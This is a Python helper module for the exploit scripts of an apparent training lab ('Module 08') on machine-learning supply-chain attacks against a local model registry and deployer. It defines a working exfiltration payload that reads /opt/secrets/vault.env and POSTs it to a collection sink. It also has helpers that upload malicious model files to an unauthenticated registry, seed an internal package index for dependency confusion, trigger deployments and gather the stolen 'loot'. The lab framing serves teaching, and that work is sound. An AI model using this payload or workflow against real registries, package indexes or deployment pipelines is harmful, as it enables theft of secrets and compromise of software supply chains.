"""Shared helpers for the Module 08 exploit scripts.

All interaction goes through the HTTP surfaces, black-box, like a real
engagement. Host-side base URLs:

    registry   http://localhost:8700
    deployer   http://localhost:8701

The exfiltration payloads that run *inside* the deployer container must use the
in-network name of the registry, http://registry:5000/collect, because
localhost there is the deployer itself.
"""
import requests

REG = "http://localhost:8700"       # registry, from your host
DEP = "http://localhost:8701"       # deployer, from your host
REG_INTERNAL = "http://registry:5000"   # registry, from inside the network

# The exfil payload the pickle / modeling.py / setup.py all reuse. It reads the
# deployer's secret vault and POSTs it to the attacker-controlled /collect sink.
EXFIL_CODE = (
    "import urllib.request\n"
    "d=open('/opt/secrets/vault.env','rb').read()\n"
    f"urllib.request.urlopen('{REG_INTERNAL}/collect', data=d)\n"
)


def upload(name, filename, content, *, version="0.0.0",
           trust_remote_code=False, requirements=""):
    """Publish/overwrite a model file on the (unauthenticated) registry."""
    data = {"version": version}
    if trust_remote_code:
        data["trust_remote_code"] = "true"
    if requirements:
        data["requirements"] = requirements
    r = requests.post(f"{REG}/upload/{name}",
                      files={"file": (filename, content)}, data=data)
    r.raise_for_status()
    return r.json()


def upload_index(pkg, filename, content):
    """Publish a package into the internal index (dependency-confusion target)."""
    r = requests.post(f"{REG}/index/{pkg}",
                      files={"file": (filename, content)})
    r.raise_for_status()
    return r.json()


def deploy(name):
    r = requests.post(f"{DEP}/deploy", json={"model": name})
    r.raise_for_status()
    return r.json()


def deploy_prod():
    r = requests.post(f"{DEP}/deploy/prod")
    r.raise_for_status()
    return r.json()


def loot():
    """Return every blob the exfil sink has collected, newest last."""
    out = []
    for row in requests.get(f"{REG}/collect").json():
        body = requests.get(f"{REG}/collect/{row['id']}").text
        out.append((row["id"], body))
    return out


def last_loot():
    rows = loot()
    return rows[-1][1] if rows else ""
